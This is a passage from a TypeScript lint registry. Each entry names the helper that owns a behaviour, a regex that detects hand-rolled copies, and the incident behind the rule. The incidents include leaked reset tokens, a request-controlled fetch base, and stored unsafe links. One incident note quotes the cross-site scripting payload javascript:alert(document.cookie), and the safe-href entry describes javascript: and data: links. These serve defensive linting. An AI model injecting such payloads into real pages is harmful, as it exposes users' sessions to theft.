// "I do this" — the register of capabilities that must have exactly one owner.
//
// Every entry here replaces a bespoke lint script. The scripts were all the same
// three shapes wearing different clothes, so this is the shape, and
// lint-capabilities.ts is the one runner.
//
// WHAT A DECLARATION CANNOT DO, stated up front because it is the whole limit of
// this idea: a hand-rolled copy never declares anything. Nobody registered a
// rival "receipt address" control - someone wrote `<code>{address}</code>` in a
// page. So every entry needs a `detect` for the SHAPE of the copy, and writing
// that detector is the actual work. The registry buys uniformity and one place
// to look; it does not buy detection for free.
//
// AND SCOPE IS NOT OPTIONAL. Whether a second rendering is duplication or a
// legitimately different affordance is a judgement no rule can make. Both early
// versions of the receipt-chip lint failed exactly there: one flagged a MenuItem
// that COPIES the address and renders none of it, the other flagged the settings
// page whose entire purpose is showing it. That is why `scope` is required and
// deliberately narrow: a capability rule governs the surfaces where one shape is
// right, and says nothing about anywhere else.

export type Capability =
  | OwnsCapability
  | RequiresPropCapability
  | VocabularyCapability;

interface Base {
  /** Stable id, `<area>:<what-it-does>`. Appears in failure output. */
  id: string;
  /** One line: what this capability IS. Shown when it fails. */
  what: string;
  /** Why it must have one owner - the incident, in one sentence. */
  why: string;
}

/** One file owns an implementation; others in `scope` must not hand-roll it. */
export interface OwnsCapability extends Base {
  kind: "owns";
  /** The file allowed to implement it. */
  owner: string;
  /** The surfaces this rule governs. Never "everywhere" - see the note above. */
  scope: string[];
  /** The shape of a hand-rolled copy, matched per line. */
  detect: RegExp;
  /** When set, a `detect` hit counts only in a file that ALSO matches this
   *  somewhere: the copy is two lines that together do the thing (a click
   *  toggle is fine on its own; beside a hover-open it is the bug). */
  also?: RegExp;
  /** What to do instead. */
  use: string;
  /** Files in `scope` that do a DIFFERENT thing with the same shape, each with
   *  why. Named one by one, never a pattern, so an exemption is a decision
   *  somebody wrote down, and one whose file is gone fails as a stale scope.
   *  Prefer the file's own marker, `// capability-except <id>: <why>`
   *  (scripts/lib/capability-except.ts): this table is one shared block, and
   *  parallel PRs over different modules conflicted in it. */
  except?: Record<string, string>;
}

/** Every render site of a component must pass props it needs to be correct. */
export interface RequiresPropCapability extends Base {
  kind: "requires-prop";
  component: string;
  required: string[];
  scope: string[];
}

/** One concept, one word. `noun` bans a wrong word anywhere; `label` bans a
 *  rival phrasing only when the string IS a control label. */
export interface VocabularyCapability extends Base {
  kind: "vocabulary";
  scope: string[];
  terms: Array<{ phrase: RegExp; use: string; as: "noun" | "label" }>;
}

export const CAPABILITIES: Capability[] = [
  {
    kind: "owns",
    id: "crypto:approved-only",
    what: "md5, sha1, scrypt and bcrypt, which FIPS mode refuses or restricts, are reached through @cobblr/platform-contract/approved-crypto",
    why: "a new hash written inline works everywhere until an instance turns FIPS mode on, and then fails as a 500 on the one path nobody walked",
    owner: "packages/platform-contract/src/approved-crypto.ts",
    scope: ["api/src/**/*.ts", "api/scripts/**/*.ts", "modules/*/src/**/*.ts", "packages/*/src/**/*.ts"],
    detect: /^(?!\s*(\/\/|\*)).*(create(Hash|Hmac)\(\s*["'`](md5|sha-?1)["'`]|\bscrypt(Sync)?\s*\(|(from|import\()\s*["'`]bcrypt(js)?["'`])/i,
    use: "identifierSha1 / deviceProtocolMd5 / hashPin / pinMatches from @cobblr/platform-contract/approved-crypto; passwords go through api/src/auth/password.ts",
    except: {
      "api/src/auth/password.ts": "the password seam: bcrypt outside FIPS mode, never reached inside it",
      "modules/digifab/src/families/printers/bambu/a-print-in-the-same-filament-sends-no-purge-in-its-start-gcode.test.ts": "checks the printer file's own checksum independently",
      "modules/digifab/src/families/printers/bambu/a-printer-with-the-switch-off-is-sent-its-file-untouched.test.ts": "builds a printer file with its checksum",
      "packages/platform-contract/src/fips-mode-refuses-to-start-without-the-provider.test.ts": "asks a real FIPS process for md5 to see it refused",
      "api/src/db/sealing.ts": "opens and writes the older scrypt-derived sealed format outside FIPS mode, and refuses it inside",
    },
  },
  {
    kind: "owns",
    id: "crypto:sealed-bytes",
    what: "a new column of sealed bytes is added to the reseal's list, or a key rotation leaves it behind",
    why: "sealed text is found by its shape, sealed bytes are not: the Vault's documents were not re-encrypted by the rotation script and stopped opening after a key change",
    owner: "api/src/db/reseal.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts"],
    detect: /^(?!\s*(\/\/|\*)).*\bencryptBytes\b/,
    use: "add the table and column to SEALED_BYTES_COLUMNS in api/src/db/reseal.ts, then name the file in this row's except",
    except: {
      "api/src/db/crypto.ts": "where it is defined",
      "api/src/platform/vault.ts": "vault_files.ciphertext, listed in SEALED_BYTES_COLUMNS",
    },
  },
  {
    kind: "owns",
    id: "digifab:device-notices-declare-observation",
    what: "device notices declare their timing and safety at the sending door",
    why: "a new sender must choose live or late instead of calling a discovery a new event",
    owner: "modules/digifab/src/device-notice.ts",
    scope: ["modules/digifab/src/**/*.ts"],
    detect: /\.notifications\s*\.dispatch\s*\(/,
    use: "sendDeviceNotice with timing from noticeTiming or ObservationWatch, and an explicit urgency",
  },
  {
    kind: "owns",
    id: "digifab:a-device-difference-has-observation-time",
    what: "classifying a device difference as live or late belongs to noticeTiming",
    why: "a first reading after a restart can describe a change made while the server was absent",
    owner: "modules/digifab/src/notice-timing.ts",
    scope: ["modules/digifab/src/**/*.ts"],
    detect: /kind:\s*live\s*\?\s*["']live["']\s*:\s*["']late["']/,
    use: "noticeTiming(live, lastKnownAt, observedAt); device notices carry NoticeTiming",
  },
  {
    kind: "owns",
    id: "clipboard:one-copy-that-tells-the-truth",
    what: "putting text on the clipboard, and saying whether it got there, is copyText",
    why: "navigator.clipboard does not exist on a page opened over http, which is how a home server is opened: forty buttons called it themselves, many said Copied whatever happened, and a token shown once was lost (#10075)",
    owner: "packages/platform-web/src/copy-text.ts",
    scope: ["web/src/**/*.ts", "web/src/**/*.tsx", "modules/*/src/**/*.ts", "modules/*/src/**/*.tsx", "packages/platform-web/src/**/*.ts", "packages/platform-web/src/**/*.tsx"],
    detect: /navigator\s*(?:\?\.|\.)\s*clipboard|execCommand\(\s*["']copy["']/,
    use: "copySaying(toast, text, \"Copied\") or copyText(text) from @cobblr/platform-web/copy-text",
  },
  {
    kind: "owns",
    id: "dev-mode:one-switch-for-development-behaviour",
    what: "behaviour that exists to make development easy (tokens returned in a response, signup open by default, no rate limits, full error text) is decided by devMode(), the COBBLR_DEV_TOKENS switch, and never by a NODE_ENV comparison",
    why: "NODE_ENV defaulted to development in the base compose file, so a self-hosted server that was never marked production returned password-reset tokens to anyone who asked for them",
    owner: "api/src/platform/dev-mode.ts",
    scope: ["api/src/**/*.ts"],
    detect: /NODE_ENV\s*!==?\s*["']production["']/,
    use: "call devMode() from api/src/platform/dev-mode.ts; it is false unless COBBLR_DEV_TOKENS=true is set and the server is not production, staging, hosted or off this machine",
  },
  {
    kind: "owns",
    id: "self-calls:the-address-is-never-from-a-request",
    what: "the api's own address, the base every in-process call to its own routes is built on, is selfOrigin() and nothing a request carries: no header, query or body value becomes a fetch base",
    why: "a test-only header naming the base was read in about seventy production handlers, so any signed-in member could aim the server's own request, and the member's bearer token, at another address",
    owner: "packages/platform-contract/src/self-api.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts"],
    detect: /x-cobblr-base-url|\b(?:baseUrl|apiBase|selfBase)\b\s*[:=][^;\n]*\b(?:req|request)\.(?:headers|query|body)\b/i,
    use: "build the base from selfOrigin() (or INTERNAL_API, its one spelling per module) and call apiFetch; a link a person will open is built from publicBaseUrl(), never from a header the caller sent",
  },
  {
    kind: "owns",
    id: "places:written-under-the-tree-lock",
    what: "a place is inserted only through insertPlace, which takes the PlaceTx that only withPlaceLock hands out: its namesake check and its write share one transaction under the tree lock",
    why: "a layout applied twice at once (#9807) and a floor plan drafted twice at once (#9815) each checked for a namesake, then wrote holding nothing, so two presses made every rack and zone twice",
    owner: "packages/platform-contract/src/place-lock.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts"],
    detect: /\.insertInto\(\s*["'`]core_locations_locations["'`]|insert\s+into\s+core_locations_locations\b/i,
    use: "plan first (any AI call, fetch or file read goes here), then await withPlaceLock(db, \"<door>\", async (tx) => { re-read and check names on tx; await insertPlace(tx).values(...) }) from @cobblr/platform-contract/place-lock",
  },
  {
    kind: "owns",
    id: "device:kept-for-its-person",
    what: "what a person made on this device and could not send yet is kept in IndexedDB only through deviceKeeper, whose put, all and forget each take the person and workspace it belongs to",
    why: "the scan camera kept failed shots by workspace alone, so the next person signing in on a shared phone was offered them and a shot lost offline uploaded itself under their name (#4115)",
    owner: "packages/platform-web/src/device-keeper.ts",
    scope: ["web/src/**/*.{ts,tsx}", "packages/platform-web/src/**/*.{ts,tsx}", "modules/*/src/**/*.{ts,tsx}"],
    detect: /\bidb\.open\(|\bindexedDB\.open\(/,
    use: "const store = deviceKeeper<T>(db, storeName) from @cobblr/platform-web, with keeperOwner(getToken(), slug) as the owner of every put, all and forget; a localStorage keeper names its key with keeperKey(owner, ...)",
  },
  {
    kind: "owns",
    id: "web:a-workspace-write-goes-through-the-client",
    what: "the app writes to a workspace only through the api client (request in web/src/lib/api/client.ts), which gives every write its Idempotency-Key and keeps one made offline",
    why: "Print label posted the labels queue with a bare fetch, so a print whose reply was lost, pressed again, queued the label twice and auto-print made a second sticker (#4115)",
    owner: "web/src/lib/api/client.ts",
    scope: ["web/src/**/*.{ts,tsx}"],
    detect: /\bfetch\(\s*`\/api\/v1\/orgs\//,
    also: /\bmethod:\s*["'`](POST|PUT|PATCH|DELETE)["'`]/,
    use: "request<T>(method, `/orgs/${slug}/...`, body) from web/src/lib/api/client.ts (or an api.* method built on it)",
  },
  {
    kind: "owns",
    id: "db:a-try-lock-takes-no-connection-of-its-own",
    what: "a session advisory try-lock is taken through tryHoldExclusive, runExclusive or openLockSession, which hold every one this api takes on its one lock connection",
    why: "every sweeps.run and runExclusive dialled a connection of its own for its lock, and on a catch-up roll the new api held 87 to 101 of them still logging in beside a plan of 46: 7,246 refusals in ten minutes (staging, 2026-11-01)",
    owner: "api/src/platform/exclusive.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts"],
    detect: /\.query(<[^>]*>)?\(\s*["'`][^"'`]*pg_try_advisory_lock/,
    use: "await tryHoldExclusive(name) or platform().exclusive.run(name, work) from api/src/platform/exclusive.ts",
  },
  {
    kind: "owns",
    id: "modules:a-migration-marker-never-moves-backwards",
    what: "a workspace's module migration marker (org_modules.last_migration, migration_count) is updated only by recordModuleMarker, which never moves it backwards",
    why: "two apis in a roll each wrote the marker after releasing the ledger lock, and the older api's snapshot landed last: the newer api read 800 of 2,000 workspaces as behind again (2026-11-01)",
    owner: "api/src/modules/enable.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts"],
    detect: /^(?!\s*(\/\/|\*)).*\b(last_migration|migration_count)\s*:/,
    also: /updateTable\(\s*["']org_modules["']/,
    use: "await recordModuleMarker(orgId, moduleName, result) from api/src/modules/enable.ts",
  },
  {
    kind: "owns",
    id: "activity:a-change-and-its-history-line-commit-together",
    what: "a module records a change in History with platform().activity.transaction, which commits the change and its line together in the workspace's database",
    why: "a route wrote its record and then logged the line to the server's database, so a process dying between the two left the change with no trace of who made it (#9035, #7921)",
    owner: "api/src/platform/activity-outbox.ts",
    scope: ["modules/*/src/**/*.ts"],
    detect: /^(?!\s*(\/\/|\*)).*\.activity\.log\(/,
    use: "await platform().activity.transaction(orgId, db, async (trx, log) => { …write with trx…; await log({ … }) }), recipe on #9035",
  },
  {
    kind: "owns",
    id: "code:map-limit",
    what: "a bounded-concurrency map (at most N in flight, results in order) is mapLimit from @cobblr/platform-contract/map-limit",
    why: "four modules kept their own copy, and the workspace search kept none: it asked every kind at once, queued dozens behind a 3-connection pool, and named twelve kinds as unsearchable on a busy CI run (#7682)",
    owner: "packages/platform-contract/src/map-limit.ts",
    scope: ["modules/**/*.ts", "api/src/**/*.ts", "packages/**/*.ts"],
    detect: /^(?!\s*(\/\/|\*)).*\basync\s+function\s+(mapLimit|mapWithLimit|mapConcurrent|withConcurrency)\b/,
    use: 'import { mapLimit } from "@cobblr/platform-contract/map-limit"',
  },
  {
    kind: "owns",
    id: "code:workspace-fan-out",
    what: "a fan-out over one workspace's database is platform().db.fanOut, which holds at most the workspace pool less two of its connections",
    why: "the workspace search asked three kinds at a time, one kind's list ran several queries at once, and the search held all five of a server's connections while the workspace's next request waited behind it (#8966)",
    owner: "api/src/db/fan-out.ts",
    scope: ["modules/*/src/**/*.ts"],
    detect: /^(?!\s*(\/\/|\*)).*\bmapLimit\(/,
    use: "await platform().db.fanOut(orgId, items, async (item) => …)",
    except: {
      "modules/core-integrations/src/sync/declarative.ts": "re-fetches each row's detail from the source's own API; nothing in it reads the workspace's database",
      "modules/core-scan/src/api/import.ts": "stores an import's photos two at a time, one query after another: measured with 40 photos on a pool of three, nothing ever waited (#8966), and the budget would only halve it on CI",
    },
  },
  {
    kind: "owns",
    id: "test:platform-double",
    what: "a test's platform() is platformDouble from @cobblr/platform-contract/test-double, given the parts the test needs",
    why: "155 tests built platform() by hand, member by member, so platform().db.fanOut was missing from every one: an entries list threw inside a test's mock and answered an HTML error page, and only CI said so (#8966)",
    owner: "packages/platform-contract/src/test-double.ts",
    scope: ["api/**/*.test.ts", "modules/*/src/**/*.test.ts", "modules/*/tests/**/*.test.ts", "packages/*/src/**/*.test.ts", "web/src/**/*.test.ts", "web/src/**/*.test.tsx", "scripts/**/*.test.ts"],
    detect: /^(?!\s*(\/\/|\*)).*\bplatform:\s*\(\)\s*=>\s*\(\{/,
    use: 'platform: () => platformDouble({ … }) (import { platformDouble } from "@cobblr/platform-contract/test-double")',
  },
  {
    kind: "owns",
    id: "test:set-platform-double",
    what: "a test that installs its platform with setPlatform hands it through platformDouble, like one that mocks platform()",
    why: "86 tests called setPlatform(fake) with a fake built by hand, which #8972's double did not reach: when integration tombstones started to fan out, ten declarative-sync cases threw reading db.fanOut (#8966)",
    owner: "packages/platform-contract/src/test-double.ts",
    scope: ["api/**/*.test.ts", "modules/*/src/**/*.test.ts", "modules/*/tests/**/*.test.ts", "packages/*/src/**/*.test.ts", "web/src/**/*.test.ts", "web/src/**/*.test.tsx", "scripts/**/*.test.ts"],
    detect: /^(?!\s*(\/\/|\*|import\b)).*\bsetPlatform\((?!platformDouble\()/,
    use: "setPlatform(platformDouble(fake))",
  },
  {
    kind: "owns",
    id: "test:mocked-platform-double",
    what: "a test that answers a mocked platform() with mockReturnValue or mockImplementation hands it platformDouble, like one that calls setPlatform",
    why: "a third door past platformDouble: a platform() answered by vi.mocked(platform).mockReturnValue({ … }) is built by hand, so a registrar the kernel gains later is missing from it, the way registerRecordCheck was missing from a hand-named double and failed set 513 (#9586)",
    owner: "packages/platform-contract/src/test-double.ts",
    scope: ["api/**/*.test.ts", "modules/*/src/**/*.test.ts", "modules/*/tests/**/*.test.ts", "packages/*/src/**/*.test.ts", "web/src/**/*.test.ts", "web/src/**/*.test.tsx", "scripts/**/*.test.ts"],
    detect: /^(?!\s*(\/\/|\*)).*\bmocked\(platform\)\.mock(?:ReturnValue|Implementation)(?:Once)?\((?!platformDouble\(|\(\)\s*=>\s*platformDouble\()/,
    use: "vi.mocked(platform).mockReturnValue(platformDouble({ … }))",
  },
  {
    kind: "owns",
    id: "code:workspace-stream",
    what: "a stream opens through openWorkspaceSse (one workspace) or openPersonSse (the person's own), which let it in only while the sign-in that opened it stands and, on a workspace, while its person holds the least role it names, and close it when any of those ends",
    why: "a stream is let in once, when it opens: a removed member's open tab kept hearing which records changed after they were removed, and a lost phone's tab kept hearing them after its owner signed out everywhere; a ticket minted a minute before opened a new stream after either (#4115)",
    owner: "api/src/lib/event-stream.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts"],
    detect: /^(?!\s*(\/\/|\*)).*\bopenSse\(/,
    use: "const stream = await openWorkspaceSse(res, { orgId, signIn }); if (!stream) return;",
    except: {
      "api/src/lib/only-you-hear-your-notifications-live.test.ts": "tests the stream primitive's shutdown, with no person behind it",
      "api/src/routes/hooks.ts": "one webhook call answered in pieces: it ends with its answer, and each thing it reads is asked for with the caller's own token",
    },
  },
  {
    kind: "owns",
    id: "code:invite-status",
    what: "whether an invite can still be used is answered by inviteStatusNow, which asks the link and what can change after it was made: its maker can still give its role, and the workspace is not disabled",
    why: "nobody may make an invite above their own role, but that was asked only when it was made: an admin about to be demoted or removed made an admin join link, which runs until revoked, and walked a second account back in as an admin (#4115)",
    owner: "api/src/platform/join-invite.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts"],
    detect: /\b(inviteStatus|linkStatus)\(/,
    use: "const status = await inviteStatusNow(invite); // invite carries org_id, invited_by_user and role",
    except: {
      "api/src/routes/super-admin.ts": "the operator console's own label for a row in its listing, never a door anyone joins through",
    },
  },
  {
    kind: "owns",
    id: "code:ocr-engine",
    what: "the OCR engine is started by core-scan's ocr.ts and nowhere else, which holds it to one thread and a time bound (a test asks ocrPageMode)",
    why: "a test spawned the engine itself, without the thread bound: its threads spin on a busy runner, and a read of a fifth of a second ran into the 178 s test timeout (runs 68972 and 69086)",
    owner: "modules/core-scan/src/services/ocr.ts",
    scope: ["api/src/**/*.ts", "api/tests/**/*.ts", "modules/*/src/**/*.ts", "modules/*/tests/**/*.ts"],
    detect: /^(?!\s*(\/\/|\*)).*(\bCOBBLR_TESSERACT_BIN\b|\b(spawn|spawnSync|execFile|execFileSync|execSync)\(\s*["']tesseract\b)/,
    use: "await ocrPageMode(await preprocessForOcr(picture), 4)",
    except: {
      "modules/core-scan/src/services/form-ocr.ts": "the scanned page's own run, held to one thread too, with a longer bound and one retry",
      "modules/core-scan/src/services/an-ocr-engine-that-fails-is-a-failure-never-a-read.test.ts": "points the engine at a script that always fails",
    },
  },
  {
    kind: "owns",
    id: "code:sign-ins-end",
    what: "every write of tokens_valid_from, which ends every sign-in an account had, goes through endSignIns, which in the same transaction ends every reset link, sign-in link and pairing code sent before it, beside announceSignInsEnded, which tells the account's open streams to ask again",
    why: "requireAuth refuses a token minted before tokens_valid_from on every request, but a stream is let in once: a lost phone's open tab kept hearing which records changed after its owner signed out everywhere or changed the password; and a reset link still in the inbox chose the next password after it (#4115)",
    owner: "api/src/platform/sign-ins-ended.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts"],
    detect: /^(?!\s*(\/\/|\*)).*\btokens_valid_from:\s/,
    use: "await endSignIns(trx, userId, at, { password_hash }); announceSignInsEnded(userId); // after the write commits",
    except: {
      "api/src/db/schema.ts": "the column's type, not a write",
      "api/src/auth/signing-out-ends-a-session-made-earlier-in-the-same-second.test.ts": "a fixture row handed to the middleware, not a write",
    },
  },
  {
    kind: "owns",
    id: "code:name-order",
    what: "a module orders by a name or title through byName (or orderKey for a sort a view names, nameAfter for a keyset cursor), never a bare orderBy(\"name\")",
    why: "Postgres compared names a byte at a time, so Hex bolt M10 sat above M2 and Écrou below Flange nut on every server-paged list, and the page cannot re-sort 100 rows of thousands (#9713)",
    owner: "packages/platform-contract/src/name-order.ts",
    scope: ["modules/*/src/**/*.ts"],
    detect: /orderBy\(\s*["'`]([a-z_]+\.)?(name|title|short_name|display_name)["'`]/,
    use: '.orderBy(byName("p.name")).orderBy("p.id")  // import { byName } from "@cobblr/platform-contract/name-order"',
    except: {},
  },
  {
    kind: "owns",
    id: "code:release-before-answer",
    what: "a claim a request took is put back before its failed answer goes out (releaseBeforeAFailedAnswer), never in a finish or close hook",
    why: "a refused filing released its scan row in res.once(\"finish\"), after the 409 had gone out, so a page refetching on the refusal saw the row resolved and the book vanished from the inbox, filed nowhere (#9759)",
    owner: "packages/platform-contract/src/release-before-answer.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts"],
    detect: /res\.(once|on)\(\s*["'`](finish|close)["'`]/,
    also: /updateTable\(/,
    use: 'releaseBeforeAFailedAnswer(res, () => db.updateTable(...).set({ status: row.status }).where(...).execute())  // import { releaseBeforeAFailedAnswer } from "@cobblr/platform-contract/release-before-answer"',
    except: {},
  },
  {
    kind: "owns",
    id: "code:web-link",
    what: "every link a schema takes is a web address (http or https): webLink, never a bare zod .url()",
    why: "z.string().url() takes any scheme the URL parser reads, so a part's supplier link was stored as javascript:alert(document.cookie) and kept, and anything that rendered it as a link ran script for whoever followed it (#9709)",
    owner: "packages/platform-contract/src/web-link.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts", "packages/*/src/**/*.ts"],
    detect: /^(?!\s*(\/\/|\*)).*\.url\(\s*(\)|["'`{])/,
    use: 'supplier_url: webLink().max(500).nullable().optional()  // import { webLink } from "@cobblr/platform-contract/web-link"',
    except: {},
  },
  {
    kind: "owns",
    id: "code:refusal-sentence",
    what: "a route that refuses a request by its schema says the first issue's sentence (refusalSentence), never a ZodError's own message",
    why: "a ZodError's message is its issues as JSON, and a station's Write File to a tag showed the whole dump in its alert when the commands route refused it (#9763)",
    owner: "packages/platform-contract/src/refusal-sentence.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/api/**/*.ts"],
    detect: /ZodError[^\n]*message:\s*(error|err|e)\.message/,
    use: 'message: err instanceof z.ZodError ? refusalSentence(err) : err.message  // import { refusalSentence } from "@cobblr/platform-contract/refusal-sentence"',
    except: {},
  },
  {
    kind: "owns",
    id: "code:safe-href",
    what: "a page links a value read from a record only through safeHref, which gives undefined for anything but a web address, mailto:, tel: or a path on this site",
    why: "a link stored before the server refused other schemes (or written by an import, a share, a sync) still holds javascript: or data:, and an href straight from the record runs it for whoever taps it; the vendor site on the purchases page did (#9709)",
    owner: "packages/platform-contract/src/safe-href.ts",
    scope: ["web/src/**/*.tsx", "modules/*/src/ui/**/*.tsx", "packages/platform-web/src/**/*.tsx"],
    detect: /href=\{\s*[A-Za-z_$][\w$]*\??\.[\w$.?]+\s*\}/,
    use: '<a href={safeHref(v.website)}>  // import { safeHref } from "@cobblr/platform-contract/safe-href"; text when it is not one',
    except: {
      "web/src/components/ActivitySentence.tsx": "an activity subject's href, a route the server builds for the record (activity-subject), never a stored link",
      "web/src/pages/MeActivityPage.tsx": "an activity subject's href, a route the server builds for the record, never a stored link",
      "modules/builds/src/ui/index.tsx": "an input's subject href, a route the server builds for the record, never a stored link",
      "packages/platform-web/src/SubjectLink.tsx": "the route recordRoute resolved from a subject href the server built",
      "packages/platform-web/src/WorkspaceLink.tsx": "the target workspaceTarget built from an in-app path",
      "web/src/components/ChatRefChip.tsx": "record.path, the in-app path of a record the kinds list resolved; the outside link below is MarkdownOutsideLink, which goes through safeHref",
      "web/src/components/LiveImportModal.tsx": "source.viewHref, the in-app page of the import source this modal names",
      "web/src/components/ProviderSetupSteps.tsx": "s.href, a provider's setup page from the static list beside it",
      "web/src/components/ReceiptSourceViewer.tsx": "rendered.url, a blob: object URL this page made from the receipt it downloaded",
      "web/src/components/SandboxSaveModal.tsx": "links the server makes for this sandbox (the copy link, the cloud and self-host pages), never a stored value",
      "web/src/pages/SandboxEnded.tsx": "links the server makes for this sandbox (the self-host page, the taken workspace), never a stored value",
      "web/src/pages/BrickLinkPage.tsx": "saved.href, the in-app page of the record this page just saved",
      "web/src/pages/ScanPhoneRow.tsx": "p.failure.connectHref, the in-app settings page that fixes the failure",
    },
  },
  {
    kind: "owns",
    id: "box:backup-copy",
    what: "a backup beside a box file is made by backup_copy: declared for a week in the box's leftovers manifest, the newest three kept",
    why: "every install wrote a .bak beside its script and nothing removed one; thirty aged in /opt/ci-health and five paged the owner as undeclared leftovers (2026-10-20, core #3204)",
    owner: "scripts/lib/backup-copy.sh",
    scope: ["scripts/**/*.sh"],
    detect: /^(?!\s*(#|echo\b|printf\b)).*\bcp\b[^\n]*\.bak[-.]/,
    use: ". scripts/lib/backup-copy.sh; backup_copy <file> [tag] [why]",
  },
  {
    kind: "owns",
    id: "shell:epoch-date",
    what: "an epoch is turned into a date by epoch_date, which reads it the GNU way (-d @) and the BSD way (-r) alike",
    why: "promote-public.sh ran `date -r <epoch>`, the BSD form; GNU date reads -r as a FILE, so every release on the Linux box printed `date: 1792474924: No such file or directory` and an empty target time (2026-10-20)",
    owner: "scripts/lib/epoch-date.sh",
    scope: ["scripts/**/*.sh"],
    // Comments only are skipped: the bug sat inside an echo, as $(date -r ...).
    detect: /^(?!\s*#).*\bdate\b[^|;\n]*\s(-r\s|-d\s*"?@|--date[= ]"?@)/,
    use: ". scripts/lib/epoch-date.sh; epoch_date <epoch> [+format] (prefix TZ=... or add -u as with date)",
  },
  {
    kind: "owns",
    id: "ci:workflow-dispatch",
    what: "a workflow is dispatched through lib/forge-dispatch.mjs: once while a run of it on the commit waits or runs, never from a test to the real forge",
    why: "the merge queue's tests ran a real dispatch with the ops token and queued 33 docker-builds of one commit in five minutes (#7564, 2026-10-20)",
    owner: "scripts/lib/forge-dispatch.mjs",
    scope: ["scripts/**/*.sh", "scripts/**/*.mjs"],
    detect: /^(?!\s*(#|\/\/|\*|echo\b|printf\b)).*\/dispatches\b/,
    use: "dispatchOnce({ workflow, ref, inputs, repo, token, base }) from scripts/lib/forge-dispatch.mjs, or `node scripts/lib/forge-dispatch.mjs <workflow> --ref R [--repo O/R] [--input k=v]` from a shell script",
    except: {
      "scripts/lib/deploy-lag.mjs": "a sentence telling a person which dispatch to make, never a call",
    },
  },
  {
    kind: "owns",
    id: "auth:role-refusal-words",
    what: "a role gate's refusal is the sentence roleRefusal(allowed) builds: who may, in words",
    why: "34 copies of requireRole each answered \"Requires one of: owner, admin\", a list of role ids a person cannot act on, which an operator pressing Send on the machines page read (#6785)",
    owner: "packages/platform-contract/src/org-roles.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts"],
    detect: /requires one of: \$\{/i,
    use: "message: roleRefusal(allowed) from @cobblr/platform-contract/org-roles",
  },
  {
    kind: "owns",
    id: "digifab:camera-frames-through-the-server",
    what: "a machine's camera shows on a page from the frames the server's /camera route fetches, never from its address in an <img>",
    why: "the fleet card and the detail screen loaded a saved http camera address in the browser, which an https page blocks and a page away from the shop never reaches (#7056)",
    owner: "modules/digifab/src/api/fleet.ts",
    scope: ["web/src/**/*.tsx", "packages/platform-web/src/**/*.tsx", "modules/*/src/ui/**/*.tsx"],
    detect: /src=\{[^}]*camera_url/,
    use: "<LanCameraFill> / <LanCameraView> in web/src/features/digifab/fleet.tsx, which poll api.digifabCameraPath",
  },
  {
    kind: "owns",
    id: "share:outbox-rows-in-id-order",
    what: "the share outbox's rows are changed and removed through outboxUpdate / outboxDelete, which lock the rows they pick in id order",
    why: "Sync now's pull-forward and a running flush's mark-as-sent locked the same outbox rows in opposite orders, and Sync now answered 500 deadlock detected (#7036)",
    owner: "api/src/platform/share-outbox-rows.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts"],
    detect: /\b(updateTable|deleteFrom)\(\s*["']share_outbox["']/,
    use: "outboxUpdate((q) => q.where(...), { ... }).execute() or outboxDelete((q) => q.where(...)).execute() from api/src/platform/share-outbox-rows.ts",
  },
  {
    kind: "owns",
    id: "api:server-sent-events",
    what: "a server-sent event stream opens through openSse, which a shutdown can end so its tab reconnects",
    why: "streams opened by hand never ended, so every api stop waited out its drain, was killed, and cut every open tab at once (#6708)",
    owner: "api/src/lib/event-stream.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts"],
    detect: /["']text\/event-stream["']/,
    use: "const { send, stop } = openSse(res) from api/src/lib/event-stream.ts",
    except: {
      "modules/core-ai/src/api/chat.ts": "one reply streamed to its end, not a stream left open; it finishes on its own inside the drain",
    },
  },
  {
    kind: "owns",
    id: "views:read-a-view-query",
    what: "a saved view's query (filter, where, sort) is read off its config by viewQuery, the one reading every surface shares",
    why: "the public view, board and app readers passed only filter and sort, so a published \"Status is not Draft\" view showed its drafts to anyone with the link (#7126)",
    owner: "packages/platform-contract/src/entity-resolvers.ts",
    scope: ["api/src/**/*.ts", "modules/*/src/**/*.ts"],
    detect: /\b(cfg|vcfg|viewConfig|viewCfg)\.(filter|where)\b/,
    also: /\bentities\.list(All)?\(/,
    use: "...viewQuery(view.config, today) from @cobblr/platform-contract, and in a public reader publicViewRows from api/src/routes/public.ts",
  },
  {
    kind: "owns",
    id: "inventory:stock-writes-refresh",
    what: "a stock write in inventory's screens goes through useStockWrites, which refreshes every read of the stock it changed",
    why: "Workshop stock kept the old remaining after Use some (#5811) and again after Stock arrived (#5895): each screen refreshed what its author remembered",
    owner: "modules/inventory/src/ui/stock-writes.ts",
    scope: ["modules/inventory/src/ui/**/*.tsx", "modules/inventory/src/ui/**/*.ts", "web/src/features/inventory/**/*.tsx"],
    detect: /\bapi\.(receiveLot|transferStock|stockAdjust|stockAdjustIn|consumeStock|configureStock|loadStock|measureMaterial|mintUnit|setAllocationStatus)\(/,
    use: "const stock = useStockWrites(); stock.receiveLot(...)",
  },
  {
    kind: "owns",
    id: "choices:sort-by-size",
    what: "a list of choices is ordered by compareChoices: by the size it names, then by text",
    why: "the hook gauge picker sorted as text and read 1.0, 1.5, 10.0, 2.0 mm (#5886)",
    owner: "packages/platform-contract/src/choice-order.ts",
    scope: ["packages/platform-web/src/**/*.tsx", "packages/platform-web/src/**/*.ts", "api/src/platform/**/*.ts", "web/src/components/**/*.tsx", "web/src/pages/**/*.tsx"],
    detect: /\.sort\(\s*\(a, b\) => a(\.value|\.label)?\.localeCompare\(b(\.value|\.label)?\)/,
    also: /choice/i,
    use: "compareChoices from @cobblr/platform-contract/choice-order",
  },
  {
    kind: "owns",
    id: "digifab:job-display-name",
    what: "fabrication job titles use the saved display name with a filename fallback",
    why: "generated laser and cutter filenames hide the drawing name in the queue and fleet",
    owner: "web/src/features/digifab/jobDisplayName.ts",
